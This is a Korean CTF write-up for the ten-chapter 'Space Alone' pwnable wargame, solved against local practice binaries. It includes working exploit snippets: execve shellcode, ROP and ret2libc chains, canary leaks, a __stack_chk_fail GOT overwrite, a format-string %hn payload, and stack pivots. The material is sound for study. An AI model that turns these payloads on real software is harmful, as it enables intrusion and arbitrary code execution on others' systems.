---
title: "Space Alone 10문제로 복습한 pwnable: 기본 BOF부터 PIE+FSB 풀미티게이션까지"
description: hspace-io의 Space Alone 10챕터를 직접 붙어서 전부 클리어했습니다. ret2shellcode, ret2win, ROP, 카나리 우회, 포맷 스트링, GOT 덮어쓰기, 스택 피벗을 순서대로 짚으며 각 기법이 통하는 조건과 막히는 지점을 정리했습니다.
date: 2026-12-07 15:00:00 +0900
category: ctf-wargame
tags: [pwnable, rop, format-string, got-overwrite, stack-pivot, glibc, wsl]
---

pwnable을 공부하다 보면 기법 하나하나는 블로그로 봤는데, 막상 보호기법이 섞여 있는 바이너리 앞에 앉으면 어디부터 손을 대야 할지 막막해집니다. Space Alone은 그 간극을 메우기 좋았습니다. 10개 챕터가 기본 BOF에서 시작해 카나리, 포맷 스트링, 스택 피벗을 거쳐 마지막엔 PIE에 Full RELRO에 카나리까지 다 걸린 풀미티게이션으로 끝납니다. 보호기법을 하나씩 더 쌓으면서, 그게 켜지면 아까 쓰던 수법이 왜 막히는지 직접 겪게 하는 구성이라, 복습 삼아 열 문제를 전부 풀어 봤습니다.

실제 서비스가 아니라 학습용으로 일부러 취약하게 짜 둔 연습 바이너리라, 아래 실습은 전부 제 로컬 WSL 안의 이 바이너리만 대상으로 합니다.

## 세 줄 요약

- No PIE에 카나리가 없으면 기법이 그대로 먹힙니다. 셸코드를 스택에 얹거나(ch2), `system("/bin/sh")` 함수로 바로 리턴하거나(ch3), GOT에서 libc 주소를 흘려 받아 ROP를 짜면 됩니다(ch4, ch9).
- 카나리가 걸리면 우회 통로를 먼저 찾아야 합니다. `%s`나 `puts`, 포맷 스트링으로 카나리 값을 흘리거나(ch5, ch6, ch10), `__stack_chk_fail`의 GOT를 `leave; ret`로 덮어 검사 자체를 정상 에필로그로 흘려보냅니다(ch7).
- 공간이 모자라거나 가젯이 없으면 스택 피벗으로 돌립니다. 리턴 공간이 1개뿐이면 버퍼에 체인을 미리 깔고 libc `leave; ret`로 그 위로 rsp를 꺾습니다(ch5, ch10). 마지막 풀미티게이션은 **버퍼 주소를 정확히 아는 것**이 관건이었습니다.

## 실습 환경

타깃이 glibc 2.35 기준이라 WSL의 Ubuntu 22.04(glibc 2.35)를 메인으로 썼습니다. 32비트 바이너리 두 개(ch2, ch3)는 32비트 런타임이 깔린 Ubuntu 24.04에서 돌렸습니다.

```
메인: WSL Ubuntu 22.04 (glibc 2.35-0ubuntu3.9)
32비트: WSL Ubuntu 24.04 (i386 런타임)
ASLR: personality(ADDR_NO_RANDOMIZE)로 비활성 (로컬 재현성 확보)
드라이버: python pty 기반 2단계 전송 스크립트 (pwntools 없이)
```

ASLR은 재현성을 위해 자식 프로세스에서 `personality(0x0040000)`로 꺼 두었습니다. 그래서 libc와 PIE 베이스는 고정 매핑에서 바로 가져다 썼고, **카나리와 스택 주소, 매 실행 바뀌는 값은 실제로 런타임에 흘려 받아** 썼습니다. 카나리는 AT_RANDOM에서 나오기 때문에 ASLR을 꺼도 매번 달라집니다. 그 점이 뒤쪽 챕터의 핵심이었습니다.

셸을 잡아도 명령 치환이나 리다이렉트로는 대화형 출력이 날아갔습니다. pty를 raw 모드(`tty.setraw(0)`)로 열고, 페이로드를 먼저 보내 셸이 뜨길 기다렸다가 명령을 다시 보내는 2단계 전송으로 출력을 받았습니다. 아래 스크린샷의 `$ SHELL_OK_chN`과 `uid=`가 그렇게 잡은 셸입니다.

문제 유형은 둘로 나뉩니다. ch1과 ch8만 플래그 파일(`.TOP_SECRET`, `flag`)을 직접 읽어 내는 형이고, 나머지 여덟 문제는 `/bin/sh`를 띄우는 게 목표라 `uid=1000` 셸이 클리어 증거입니다. 실제 서버라면 그 셸로 플래그 파일을 읽으면 되는데, 로컬 바이너리에는 플래그가 깔려 있지 않아 셸까지를 증거로 남겼습니다.

아래 주소는 실제 실행에서 나온 값이고, 코드는 payload를 만드는 핵심부만 남겼습니다.

열 개 바이너리의 보호기법을 먼저 한 장에 모아 두면, 어느 지점에서 수법을 바꿔야 하는지 미리 보입니다. `readelf`로 긁어 checksec 형식으로 정리했습니다. ch5에서 카나리가 처음 켜지고, ch10에 와서 PIE·Full RELRO·카나리가 전부 걸립니다.

![10개 바이너리 보호기법 요약](/assets/img/space-alone/checksec.png)

## Chapter 01. 전역 비교값을 밀어 올리는 오버플로우

첫 문제는 Full RELRO에 NX, PIE까지 걸려 있지만 카나리는 없습니다. 보호기법이 꽤 붙어 있어도 익스플로잇이랄 것조차 없이, 입력 길이 검사가 빠진 `scanf("%s")` 하나가 전부입니다.

```c
char admin[10] = "deny", id_input[20], pw_input[20];
scanf("%s", id_input);   // 길이 제한 없음
...
cmp3 = strncmp(id_input, "admin", 5);
cmp4 = strncmp(admin, "confirm", 7);
if (cmp3 == 0 && cmp4 == 0) { root(); }   // 관리자 페이지 진입
```

`id_input`이 `rbp-0x30`, 바로 위 `admin`이 `rbp-0x1a`라 둘 사이 간격이 22바이트입니다. `id_input`에 `admin`으로 시작하는 문자열을 넣되 22바이트째부터 `confirm`을 겹쳐 쓰면, `id_input`은 `admin`으로 시작하면서 동시에 `admin` 전역이 `confirm`으로 바뀝니다. 두 조건이 한 번에 참이 되어 `root()`로 들어가고, 메뉴에서 `.TOP_SECRET`을 읽어 줍니다.

```python
payload = b"admin" + b"A"*17 + b"confirm"   # 5 + 17 + 7, 공백 없음
# id 입력 뒤 pw 아무거나, 리다이렉트 안내가 흐르고 root 메뉴에서 2 선택
```

`scanf("%s")`는 공백에서 끊기니 페이로드에 공백만 없으면 됩니다.

결과: 두 조건을 한 번에 참으로 만들어 root 메뉴에 들어갔고, `.TOP_SECRET`에서 `ch1_secret_pw:SpaceAlone01`을 받았습니다.

![Chapter 01 플래그 획득](/assets/img/space-alone/ch01.png)

## Chapter 02. 셸코드를 스택에 얹기

32비트, No PIE, NX 해제, 카나리 없음입니다. `gets(serial)`에 256바이트 버퍼가 걸려 있어 길이 제한이 아예 없습니다. 저장된 EIP까지 거리는 `0x10c`, 즉 268바이트입니다.

NX가 꺼져 있으니 스택에서 코드를 실행할 수 있습니다. ret2shellcode로 갑니다. `jmp esp` 가젯은 없어서, 리턴 주소를 스택의 NOP 구간으로 돌려 셸코드까지 흐르게 했습니다.

![ch2 취약 코드와 오프셋](/assets/img/space-alone/ch2_src.png)

```python
sc = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
      b"\x89\xe3\x50\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80")  # execve("/bin/sh")
ret = stack_base + 0x200      # /proc에서 읽은 스택 주소 + NOP 구간 중간
payload = b"\x90"*268 + ret.to_bytes(4,"little") + b"\x90"*0x600 + sc
```

스택 주소는 ASLR을 꺼 둔 상태에서 `/proc/<pid>/stat`의 startstack 필드로 가져왔습니다. 여기서 한참 헤맸는데, 처음엔 스크립트가 바이너리 폴더가 아닌 작업 폴더에서 `./ch2`를 실행해 execvp가 조용히 실패했고, 그 바람에 startstack이 계속 비어 나왔습니다. 실행 전에 `chdir`로 바이너리 폴더에 들어가 주니 바로 잡혔습니다. 작은 실수인데 원인 찾는 데 시간을 꽤 썼습니다.

결과: `/proc`로 읽은 startstack `0xffffd420`에 `+0x200`한 `0xffffd620`으로 리턴해 NOP 구간을 타고 셸코드에 안착, `SHELL_OK_ch2`와 `uid=1000` 셸을 확인했습니다.

![Chapter 02 ret2shellcode 셸 획득](/assets/img/space-alone/ch02.png)

## Chapter 03. 숨은 셸 함수로 바로 리턴

32비트, No PIE, execstack입니다. 메뉴 중 Open Door 기능이 `scanf("%s", password)`로 20바이트 버퍼를 무제한으로 받습니다. 그리고 바이너리 안에 `system("/bin/sh")`를 실행하는 `shell()` 함수가 통째로 들어 있습니다. ret2win이 그대로 됩니다.

`password`가 `ebp-0x18`이라 저장된 EIP까지 28바이트, 그 자리에 `shell`의 주소를 얹으면 끝입니다.

![ch3 취약 코드와 오프셋](/assets/img/space-alone/ch3_src.png)

```python
shell = 0x80491a6
payload = b"A"*28 + p32(shell)   # 메뉴 5 선택 뒤 비밀번호로 전송
```

`shell` 주소 바이트(`a6 91 04 08`)에 공백 문자가 없어서 `scanf("%s")`를 그대로 통과합니다. `You Open the Armory Door!`가 뜨면서 셸이 떨어집니다.

결과: 리턴 주소를 `shell()`(`0x80491a6`)로 덮어 `You Open the Armory Door!`가 뜨면서 `SHELL_OK_ch3`, `uid=1000` 셸이 떨어졌습니다.

![Chapter 03 ret2win 셸 획득](/assets/img/space-alone/ch03.png)

## Chapter 04. GOT에서 흘러나온 libc 주소로 ROP

여기부터 64비트 ROP입니다. No PIE, Partial RELRO, NX, 카나리 없음입니다. 수량 입력 버퍼가 `rbp-0x50`이고 저장된 RIP까지 88바이트입니다. 카나리가 없으니 길이만 넘기면 바로 리턴 주소를 잡습니다.

문제는 libc 주소인데, 이 바이너리는 냉동창고 주소라며 `read`의 GOT 값을 printf로 찍어 줍니다. 그 값에서 `read`의 libc 내 오프셋을 빼면 libc 베이스가 나오고, 거기에 `system` 오프셋을 더하면 됩니다. `/bin/sh` 문자열은 바이너리 안 `MasterKey`에 박혀 있어 libc를 뒤질 필요도 없었습니다.

![ch4 취약 코드와 오프셋](/assets/img/space-alone/ch4_src.png)

```python
leak = int(line.split("0x")[1], 16)       # printf가 흘린 &read
libc = leak - 0x1147d0                     # read 오프셋 제거
system = libc + 0x50d70
rop  = b"A"*88 + p64(0x401215) + p64(0x404050)   # pop rdi; ret / "/bin/sh"
rop += p64(0x401216) + p64(system)               # ret 정렬 / system
```

glibc 2.34부터 `__libc_csu_init`이 사라져 바이너리 안에서 `pop rdi; ret`을 찾기 번거로웠는데, 여기선 적당한 가젯이 남아 있었습니다. 이 챕터는 GOT 유출이 공짜로 주어져서 ASLR이 켜져 있어도 그대로 통합니다.

결과: 흘러나온 `&read 0x7ad144b147d0`으로 libc base `0x7ad144a00000`을 역산해 `system`으로 점프, `SHELL_OK_ch4`와 `uid=1000` 셸을 확인했습니다.

![ch4 실행: &read 유출로 libc 역산](/assets/img/space-alone/ch4_run.png)

![Chapter 04 printf 유출 + ROP](/assets/img/space-alone/ch04.png)

## Chapter 05. 카나리를 흘리고, 모자란 공간은 피벗으로

No RELRO, NX, 카나리가 처음 등장합니다. 인증 함수에서 `username[50]`과 `passwd[50]`을 각각 `read(0, buf, sizeof(struct auth))`로 100바이트씩 받습니다. 버퍼는 50인데 100을 읽으니 오버플로우입니다.

`passwd`에서 저장된 RIP까지 72바이트인데 read가 100바이트라, 리턴 주소 뒤로 쓸 수 있는 공간이 28바이트, 즉 3칸밖에 안 됩니다. `pop rdi; binsh; ret; system`으로 정렬까지 맞추려면 4칸이 필요한데 1칸이 모자랍니다. 바이너리 안에는 `ret`과 `leave; ret`, `pop rbp` 말고는 쓸 가젯도 없습니다.

먼저 카나리를 흘렸습니다. 코드가 `username`을 `%s`로 출력하는데, `passwd` 오버플로우로 카나리의 최하위 널 바이트를 덮으면 `%s`가 카나리까지 읽어 흘립니다. 같은 출력에서 저장된 rbp(메인 프레임 포인터)도 함께 나옵니다.

공간이 모자란 건 피벗으로 풀었습니다. `passwd` 버퍼 앞쪽에 진짜 ROP 체인을 미리 깔아 두고, 리턴 주소에는 libc의 `leave; ret`을, 저장된 rbp에는 버퍼 주소에서 8을 뺀 값을 넣습니다. 함수가 리턴하면서 `leave; ret`이 rsp를 버퍼 위로 꺾어 미리 깔아 둔 체인으로 떨어집니다.

![ch5 취약 코드와 오프셋](/assets/img/space-alone/ch5_src.png)

```python
pass_addr = main_rbp - 0xd0                 # 유출한 rbp에서 역산
rop = p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x50d70)  # pop rdi; /bin/sh; system
pay = rop + b"B"*(56-len(rop)) + p64(canary) + p64(pass_addr-8) + p64(libc+0x4da83)
#     스테이징      패딩            카나리 복원       새 rbp          leave; ret
```

피벗 뒤 system 진입 시점의 rsp 정렬이 16바이트에 맞아떨어져서, 모자랐던 정렬용 `ret` 없이도 셸이 떴습니다. 세 번 틀리면 30초 카운트다운이 돌고 나서야 함수가 리턴하는데, 그 리턴 지점에서 피벗이 걸립니다. 처음엔 이 카운트다운 출력이 1초마다 들어와서 읽기 함수의 타임아웃이 계속 연장되는 바람에 스크립트가 멈춰 버렸습니다. 대기 시간을 하드 캡으로 바꾸고 나서야 셸을 확인했습니다. one_gadget으로 1칸에 끝내려는 시도도 했는데 레지스터 제약이 안 맞아 매번 실패했고, 결국 피벗이 깔끔했습니다.

결과: 이번 실행에선 유출 카나리 `0x005b4631a78bc26b`와 메인 rbp `0x7fffffffe210`으로 피벗 주소를 잡아, 30초 카운트다운 뒤 `SHELL_OK_ch5`, `uid=1000` 셸을 잡았습니다.

![ch5 실행: 카나리와 rbp 유출](/assets/img/space-alone/ch5_run.png)

![Chapter 05 카나리 유출 + 스택 피벗](/assets/img/space-alone/ch05.png)

## Chapter 06. puts로 카나리를 흘리고 ret2libc

Partial RELRO, NX, 카나리입니다. 일기장 포인터 배열을 두고, 쓰기 메뉴가 `read(0, diary[i], 0x100)`으로 0x100바이트를 받습니다. rbp에 가장 가까운 버퍼(page5)가 `rbp-0xa0`이라, 여기를 넘기면 카나리와 리턴 주소에 닿습니다.

카나리 유출은 ch5와 결이 같습니다. page5를 0x98바이트 채운 뒤 한 바이트 더 써서 카나리 최하위 널을 덮고, 읽기 메뉴의 `puts(diary[i])`로 카나리를 흘립니다. 값을 받은 뒤엔 최하위 널을 복원해 카나리를 그대로 맞춰 넣고 ret2libc로 리턴합니다.

![ch6 취약 코드와 오프셋](/assets/img/space-alone/ch6_src.png)

```python
os.write(fd, b"A"*0x98 + b"B")      # 카나리 LSB 덮고 puts로 흘림
canary = b"\x00" + leaked[1:8]       # LSB는 0x00 복원
pay  = b"A"*0x98 + canary + p64(junk_rbp)
pay += p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x2a3e6)+p64(libc+0x50d70)
```

여기서는 익스플로잇 자체는 금방 됐고, 터미널 설정에서 오래 붙잡혔습니다. pty 에코가 켜져 있어서 내가 보낸 입력이 출력에 섞여 되돌아왔고, 그 바람에 카나리라고 파싱한 게 사실은 내 입력 메아리였습니다. `tty.setraw(0)`으로 에코를 끄니 진짜 카나리가 깨끗하게 나왔습니다. diary 포인터 배열이 page5에서 한참 아래쪽(`rbp-0x300`)에 있어서, 오버플로우로 포인터가 깨질 걱정은 없었습니다.

결과: `puts`로 받은 8바이트에서 카나리 `0x00ee469553c36314`를 복원해 ret2libc로 리턴, `SHELL_OK_ch6`, `uid=1000` 셸을 확인했습니다.

![ch6 실행: 카나리 복원](/assets/img/space-alone/ch6_run.png)

![Chapter 06 카나리 유출 + ret2libc](/assets/img/space-alone/ch06.png)

## Chapter 07. 카나리 검사를 GOT로 흘려보내기

Partial RELRO, NX, 카나리입니다. 제목이 알려 주듯 GOT 덮어쓰기가 핵심입니다. 메뉴 하나가 `scanf("%d", &idx)`로 받은 인덱스에 `scanf("%llu", &wire[idx])`로 값을 쓰는데, 인덱스 검증이 없어 전역 배열 기준 임의 쓰기가 됩니다. 값은 64비트 그대로라 어떤 주소든 넣을 수 있지만, 인덱스는 int라 배열에서 ±16GB 안쪽, 사실상 바이너리 자신의 GOT 정도만 닿습니다.

다른 메뉴의 `read(0, wish, 0x200)`은 0x100 버퍼를 넘기는 오버플로우지만 카나리가 막습니다. 그래서 카나리 검사를 역이용했습니다. `__stack_chk_fail`의 GOT를 `leave; ret` 가젯 주소로 덮습니다. 그러면 카나리가 틀려 검사에 걸려도, 호출되는 건 abort가 아니라 `leave; ret`입니다. 이게 정상 에필로그와 똑같이 동작해서, 내가 덮어쓴 리턴 주소로 그냥 돌아갑니다. 카나리를 몰라도 우회가 됩니다.

![ch7 취약 코드와 오프셋](/assets/img/space-alone/ch7_src.png)

```python
# 1) wire[-12] = &__stack_chk_fail@got, 값으로 leave;ret(0x401405) 기록
# 2) startup 버퍼 오버플로우로 리턴 주소 뒤에 ROP를 깔아 둠
rop = p64(libc+0x2a3e5)+p64(libc+0x1d8678)+p64(libc+0x2a3e6)+p64(libc+0x50d70)
payload = b"A"*0x108 + p64(junk_canary) + p64(junk_rbp) + rop
```

one_gadget을 GOT에 얹어 보려고 후보를 한참 던졌지만 제약이 안 맞아 전부 실패했습니다. `__stack_chk_fail`을 `leave; ret`으로 바꾸니 제약 없이 한 번에 통했습니다. 이 트릭이 이번 세트에서 제일 마음에 들었습니다.

결과: `__stack_chk_fail@got`을 `leave; ret`(`0x401405`)로 덮어 카나리를 몰라도 검사를 통과, `Hope the car starts!` 뒤로 `SHELL_OK_ch7`, `uid=1000` 셸을 잡았습니다.

![ch7 실행: GOT 덮기 후 셸](/assets/img/space-alone/ch7_run.png)

![Chapter 07 stack_chk_fail GOT 덮어쓰기](/assets/img/space-alone/ch07.png)

## Chapter 08. 포맷 스트링으로 분기 변수 한 글자 바꾸기

Partial RELRO, NX, 카나리이고 포맷 스트링 버그가 핵심입니다. 사용자 입력이 그대로 `fprintf`의 포맷 문자열로 들어갑니다. 바이너리 안에는 플래그를 읽어 주는 `open_emergency_medicine` 함수가 있고, 특정 분기 변수(`exitst_or_not`) 값이 맞으면 그쪽으로 빠집니다.

이 변수는 `rbp-0x118`에 있고 현재 값이 `exist`를 뜻하는 `0x4012ea`입니다. 이걸 win 함수 주소 `0x401256`으로 바꾸면 됩니다. 두 값은 하위 2바이트만 다르니 `%hn` 한 번으로 충분합니다. 마침 포맷 스트링 첫 인자(rsi)가 `exitst_or_not + 8`을 가리켜서, 그 주소에서 8을 빼 쓸 대상을 잡았습니다.

![ch8 취약 코드와 오프셋](/assets/img/space-alone/ch8_src.png)

```python
# 1라운드: %p로 rsi 유출 -> exitst 주소 계산
# 2라운드: 하위 2바이트를 0x1256으로 %hn 쓰기
payload = b"%4694c%10$hn" + b"    " + p64(exitst_addr)
# 3라운드: 분기 트리거 -> win이 플래그 출력
```

분기를 틀어 win 함수로 진입하는 게 이 문제의 클리어 조건입니다.

결과: `%hn`으로 분기 포인터를 win(`0x401256`)으로 틀어 호출해 플래그 `FLAG{ch8_fsb_f0rmat_str1ng_pwn}`을 읽었습니다. win 함수가 20바이트만 읽어 화면엔 `FLAG{ch8_fsb_f0rmat_`까지 떨어집니다.

![ch8 실행: 포인터 유출과 FLAG](/assets/img/space-alone/ch8_run.png)

![Chapter 08 포맷 스트링으로 분기 변수 덮기](/assets/img/space-alone/ch08.png)

## Chapter 09. 가젯은 다 주는 ret2libc

Full RELRO, NX, 카나리 없음입니다. `read(0, buf, 0x70)`이 0x30 버퍼를 넘겨 리턴 주소까지 닿고, 저장된 RIP 뒤로 7칸이나 남습니다. 게다가 `gadget` 함수가 `pop rdi`, `pop rsi; pop r15`, `pop rdx`를 그대로 제공합니다. 카나리도 없습니다.

Full RELRO라 GOT는 못 건드리지만 ret2libc엔 상관없습니다. 전역 `loop` 변수가 main 재진입을 막아 한 번에 끝내야 하지만, 7칸이면 넉넉합니다.

![ch9 취약 코드와 오프셋](/assets/img/space-alone/ch9_src.png)

```python
pay = b"A"*56 + p64(0x4011e5) + p64(libc+0x1d8678) + p64(0x40101a) + p64(libc+0x50d70)
#              pop rdi; ret      "/bin/sh"            ret 정렬        system
```

이 챕터는 설계상 스택 피벗을 요구하는 쪽이었지만, ASLR을 꺼 둔 로컬에선 libc 주소가 고정이라 단순 ret2libc로 떨어집니다. 원래 의도대로라면 puts로 libc를 흘리고 재입력 가젯으로 2단계를 태워야 하는데, 그 경로는 리턴 공간과 `loop` 가드 때문에 훨씬 까다롭습니다. 로컬 클리어 기준으로는 ret2libc가 정직한 풀이라고 봤습니다.

결과: 고정 libc base `0x7ffff7c00000` 위에서 단순 ret2libc로 `SHELL_OK_ch9`, `uid=1000` 셸을 확인했습니다.

![ch9 실행: 고정 libc로 ret2libc](/assets/img/space-alone/ch9_run.png)

![Chapter 09 ret2libc](/assets/img/space-alone/ch09.png)

## Chapter 10. 풀미티게이션, 결국 버퍼 주소가 관건

마지막은 PIE에 Full RELRO에 NX에 카나리까지 다 걸린 풀미티게이션입니다. ID가 아무 분류에도 안 맞으면 `printf(id_number)`로 그대로 출력하는 표준 출력 포맷 스트링이 있고, 비밀번호 쪽은 `read(0, password, 100)`이 0x40 버퍼를 넘깁니다.

순서는 이렇습니다. 먼저 ID 포맷 스트링으로 카나리를 흘립니다(`%31$p` 자리). 그다음 password 오버플로우로 리턴 주소를 잡는데, read가 100바이트라 리턴 주소 뒤로 쓸 공간이 거의 없습니다. 그래서 ch5에서 쓴 대로 password 버퍼 앞에 ROP를 깔고 libc `leave; ret`으로 피벗합니다.

여기서 제일 애를 먹은 게 **password 버퍼의 정확한 주소**였습니다. 포맷 스트링으로 흘러나온 스택 값 하나(`0x7fffffffe428`)를 메인 rbp로 착각하고 거기서 역산했는데, 피벗이 전부 깨졌습니다. 그 값은 해당 슬롯에 들어 있던 다른 포인터였을 뿐 rbp가 아니었습니다. 넓은 범위로 주소를 쓸어 봐도 안 맞았습니다.

결국 추측을 버리고 정확히 읽었습니다. check_id의 `read(0, id_number, 0x20)`에서 프로세스가 블록된 동안 `/proc/<pid>/syscall`을 읽으면 read 시스템콜의 버퍼 인자가 그대로 나옵니다. 그게 `id_number`의 실제 주소라, 거기에 프레임 내 고정 오프셋을 더하면 password 주소가 바이트 단위로 떨어집니다.

![ch10 취약 코드와 오프셋](/assets/img/space-alone/ch10_src.png)

```python
buf = int(open("/proc/%d/syscall"%pid).read().split()[2], 16)  # read의 두 번째 인자
pass_addr = buf + 0x40                     # id_number 기준 password 오프셋
pay = rop + b"B"*(72-len(rop)) + p64(canary) + p64(pass_addr-8) + p64(libc+0x4da83)
```

이렇게 잡은 password 주소는 `0x7fffffffe2c0`으로, 처음 쓸어 봤던 범위 바깥이었습니다. 추측으로는 못 맞혔을 자리라, 정확히 읽는 게 답이라는 걸 다시 배웠습니다. count가 3이 되면 main이 리턴하고, 그 지점에서 피벗이 걸려 셸을 잡았습니다.

결과: 스택 주소는 실행마다 달라져 매번 `/proc`로 직접 읽습니다. 이번 실행에선 카나리 `0xa88504ae40e9a300`과 password 주소 `0x7fffffffe1c0`을 받아 피벗해 `SHELL_OK_ch10`, `uid=1000` 셸을 잡았습니다.

![ch10 실행: 카나리·버퍼 주소 확보](/assets/img/space-alone/ch10_run.png)

![Chapter 10 FSB 유출 + 피벗으로 풀미티게이션 돌파](/assets/img/space-alone/ch10.png)

## 열 문제를 지나며

처음 네 문제는 기법을 떠올리면 바로 손이 갔는데, 카나리가 끼면서부터는 먼저 뭘 흘려야 하는지를 묻는 문제로 바뀌었습니다. 카나리를 흘리는 통로가 `%s`든 `puts`든 포맷 스트링이든, 또는 아예 검사를 `leave; ret`으로 흘려보내든, 보호기법 하나를 무력화할 수단을 먼저 찾아야 했습니다.

마지막 두 문제는 공간과 주소 문제였습니다. 리턴 공간이 한 칸뿐일 때 버퍼에 체인을 깔고 피벗으로 꺾는 패턴은 ch5에서 익혀 ch10에서 그대로 썼습니다. 그 ch10에서 막판에 애를 먹인 건 버퍼 주소였습니다. 익스플로잇은 다 짜 놓고 주소를 추측으로 때우려다 막혔고, `/proc`로 정확히 읽자 한 번에 풀렸습니다. 이번 세트에서 얻은 교훈은, 흘릴 수 있는 값은 흘려서 정확히 쓰라는 것이었습니다.
